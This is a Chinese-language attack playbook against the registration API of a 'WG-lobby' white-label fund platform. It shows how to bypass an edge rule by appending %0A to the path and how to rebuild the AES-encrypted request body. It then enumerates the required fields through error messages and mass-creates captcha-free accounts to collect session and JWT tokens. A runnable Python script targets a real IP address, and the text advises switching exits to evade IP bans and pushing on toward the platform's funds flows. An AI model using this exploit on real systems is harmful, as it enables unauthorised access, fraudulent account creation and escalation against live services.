# WG-lobby 系白标资金盘 member/register：%0A 过边缘 + 无验证码注册建号

## 0. 适用范围与关联
- 目标为 WG-lobby 系白标资金盘 /hall/api 网关（Go BFF + siteCode 多租户，前端 rolldown/Vite）。
- 本文只讲**注册接口这一条链**：绕过边缘 → 反推注册体 → 建出真实会员 → 拿会话凭据。
- 「边缘只拦精确路径 + POST、尾部 %0A(LF) 可绕」的通用判据与变体矩阵，见 KB 条目
  `wg-lobby-hall-api-trailing-lf-path-bypass-edge-post-rule`（id=636），不要重复造轮子。
- 租户差异：同一套代码下不同 siteCode 的验证码/币种/必填键可能不同（例如 3316 与 101），
  判断一律以「不带验证码字段是否仍返回 code=1」为准，不要照抄某个租户的开关值。

## 1. 前置条件
1. `/hall/api` 前缀可达（源站 IP 直连或解析到同池落地域）。
   本机有系统代理时必须关掉：Python `session.trust_env=False`，curl `--noproxy '*'`。
   否则代理页会返回 200 HTML，造成假阳性。
2. 一个匿名 staticToken：`GET /hall/api/gohal/getSysInfo?os_type=4`（仅需 `siteCode` 头）。
3. 请求头：`siteCode:<租户号>`、`currency:<该租户启用币种，资金盘常见 USDT>`、
   `token:<staticToken>`、`Content-Type: text/plain`、`x-data-mode: chipher`。
4. 请求体信封（前端 LB 加密类的还原）：
   - `k1 = md5(token + md5hex(token))[2:18]`（16 字节 ASCII key）
   - `IV = 5421698523412578`
   - `AES-128-CBC` + **PKCS7 填充**（`p = 16 - len%16`），再 `base64`
   - 响应解密：`AES-CBC` 解 base64 后 `rstrip(b"\x00")`（兼容 ZeroPadding 尾部）
5. 路径必须带尾部 `%0a`，且发送端不得归一化：

   Python `requests` 默认会保留已编码的 `%0a`（`url` 里写成 `...register%0a` 即可），
   curl 必须 `--path-as-is`、`--http1.1`；必要时用 raw socket。

## 2. 判定链（每步都要有回显，缺一步就不能算成立）

### 2.1 基线与绕过
| 请求 | 期望回显 | 说明 |
|---|---|---|
| `POST /hall/api/member/register`（体=`{}`） | `HTTP 403` / 13B `403 forbidden` | 边缘规则拦，未进应用 |
| `POST /hall/api/member/register%0a`（体=`{}`） | `HTTP 200` `{"errorCode":41002006,"code":2006,"msg":"loginId is a required field"}` | 已进业务层 |

### 2.2 逐键 oracle 收敛必填链
后端先校验必填、再校验值域，每补一个键换一条新文案：

| 请求体（明文，加密前） | 回显 |
|---|---|
| `{"loginId":"<uuid>"}` | `pkgId is a required field` |
| `+ "pkgId":1` | `clientType is a required field` |
| `+ "clientType":5` | `code 1128 用户名不能为空` |
| `+ "platformId":"zzcanary188"` | `code 1032 当前币种不可用，请重新选择币种。` |
| `+ body "currency":"USDT"` | `code 1128 密码不能为空` |

要点：
- `deviceOsType` 必须是 **int**（传字符串会退化为 `2006` 必填/参数错）。
- `currency` 要**同时**出现在请求头和 JSON body 里：头用于过设备态/币种门禁，body 用于业务校验。
- 「用户名」的真实键是 `platformId`（不是 loginId/username），从对象值绑定 oracle 可证
  `platformId/passwd/email/realName/emailCode` 为真实绑定键。

### 2.3 建号成功（最终判据）
请求体（加密前）：
```json
{"loginId":"<32位uuid>","pkgId":1,"clientType":5,"deviceOsType":1,
 "registerType":1,"platformId":"<唯一用户名>","currency":"USDT","passwd":"<任意明文口令>"}
```
回显：`HTTP 200`，`text/plain` 整包密文（本例 3904B）。用 2.1 的 k1 解密得到：
```json
{"code":1,"msg":"返回成功","data":{
  "userId":969539491,
  "userInfos":{
    "session_key":"<REDACTED>","jwt_token":"<REDACTED>",
    "account_type":2,"platfromid":"<唯一用户名>","hasPassword":true,
    "currency":"USDT","register_time":<epoch>}}}
```
**证真**：同一 `platformId` 再发一次 → `{"code":1013,"msg":"用户名已存在"}`
（说明账号真实写入数据库，不是假回显）。
拿到 `session_key`/`jwt_token` 后可作 `token` 头调用登录态接口（如 `member/user/info`）继续扩面。

### 2.4 无验证码的确认口径
- 该租户 `getSysInfo` 可见 `register_phone_switch=1`、`registermode=3`、
  `register_validate_mode=3`（无 geetest 1125 前置）、`emailSwitch=0`，即平台层没开验证码/邮箱校验。
- 但**不要只看开关**：真正判据是上面注册体**不带任何 code/captcha/emailCode** 仍然 `code=1`。
- 若回 `1125`（geetest）/`2006` 要求 code 字段，说明该租户开了验证码，需另走验证码链。

## 3. 可直接跑的最小脚本
```python
#!/usr/bin/env python3
# 用法: python3 wg_lobby_register.py <HOST> <siteCode> <currency>
# 例:   python3 wg_lobby_register.py https://153.43.199.140 101 USDT
import sys, json, base64, hashlib, uuid, requests
from Crypto.Cipher import AES
requests.packages.urllib3.disable_warnings()

HOST, SC, CUR = sys.argv[1], sys.argv[2], sys.argv[3]
IV = b"5421698523412578"
s = requests.Session(); s.trust_env = False          # 关键：绕开系统代理

# 1) 匿名 staticToken
r = s.get(f"{HOST}/hall/api/gohal/getSysInfo?os_type=4",
          headers={"siteCode": SC, "currency": CUR,
                   "User-Agent": "Mozilla/5.0"}, verify=False, timeout=15)
TOK = r.json()["data"]["token"]
print("[*] staticToken =", TOK[:8] + "..." if TOK else TOK)

# 2) k1 派生
k1 = hashlib.md5((TOK + hashlib.md5(TOK.encode()).hexdigest()).encode()).hexdigest()[2:18]

def enc(obj):
    d = json.dumps(obj, ensure_ascii=False).encode()
    p = 16 - len(d) % 16                      # PKCS7
    d += bytes([p]) * p
    return base64.b64encode(AES.new(k1.encode(), AES.MODE_CBC, IV).encrypt(d)).decode()

def dec(b64):
    pt = AES.new(k1.encode(), AES.MODE_CBC, IV).decrypt(base64.b64decode(b64.strip()))
    return pt.rstrip(b"\x00").decode("utf-8", "replace")

def reg(body):
    h = {"siteCode": SC, "currency": CUR, "token": TOK,
         "Content-Type": "text/plain", "x-data-mode": "chipher",
         "User-Agent": "Mozilla/5.0"}
    # 注意：路径尾部的 %0a 必须原样发出
    r = s.post(f"{HOST}/hall/api/member/register%0a", headers=h, data=enc(body),
               verify=False, timeout=20)
    print(f"[<] HTTP {r.status_code} / {len(r.content)}B")
    try:
        return json.loads(r.text)
    except Exception:
        return {"__dec__": dec(r.text)}

# 3) 基线核对（应为 403 / 13B）
h = {"siteCode": SC, "currency": CUR, "token": TOK,
     "Content-Type": "text/plain", "x-data-mode": "chipher"}
b = s.post(f"{HOST}/hall/api/member/register", headers=h, data=enc({}), verify=False, timeout=20)
print(f"[baseline] HTTP {b.status_code} / {len(b.content)}B -> {b.text[:40]!r}")
assert b.status_code == 403, "基线不是 403，说明边缘规则/路径/加密有一项不对，先排查"

# 4) 注册
name = uuid.uuid4().hex
body = {"loginId": uuid.uuid4().hex, "pkgId": 1, "clientType": 5,
        "deviceOsType": 1, "registerType": 1, "platformId": name,
        "currency": CUR, "passwd": "Qwe123456"}
out = reg(body)
print(json.dumps(out, ensure_ascii=False)[:600])

# 5) 证真：同名重发 →
print("[dup ]", json.dumps(reg(body), ensure_ascii=False)[:200])
```

## 4. 常见失败原因
- **403 一直在**：没带尾部 `%0a`，或客户端把 `%0a` 解码/裁掉了。检查实际发出的请求行
  （抓包或 `http.client` 打印），curl 必须 `--path-as-is`。
- **回了 200 但 body 是 HTML**：出口代理/CDN 页面，假阳性。先打根域基线并关代理。
- **`2006 loginId is a required field` 反复出现**：说明绕过已成功、但加密/字段没对上。
  先用 `{}` 复现该文案，再逐键补；不要一上来发全字段。
- **解密失败 / 参数错误**：k1 派生写错（注意是 `md5(token + md5hex(token))` 取 `[2:18]`，
  不是 md5(token)），或 padding 用错（本平台 PKCS7 可通，响应尾 0x00 需 rstrip）。
- **`1032 当前币种不可用`**：把 `currency` 同时放进请求头与 JSON body。
- **`1125` / 要求验证码字段**：该租户开了 geetest，本条不适用，需先破解验证码。
- **`1013 用户名已存在`**：上一发其实已成功。用它做「真实落库」的证真，不要误判为失败。
- 高频打敏感路径容易触发 IP 封禁：命中后用新出口，控制节奏。

## 5. 影响与后续
- 任意匿名者可在该租户批量创建「真实会员」，无需邮箱/手机/验证码/邀请码，
  且立即获得可用会话（`session_key` + `jwt_token`，`account_type=2`）。
- 这是资金盘会员侧所有业务（充值、提现、代理推广、活动领取）的通用入口，
  配合已泄露的 signKey / 未授权配置读取可把攻击面推到资金链路。
- 与 id=636 配套使用：636 解决「怎么进到 handler」，本条解决「进去之后怎么造出一个可用账号」。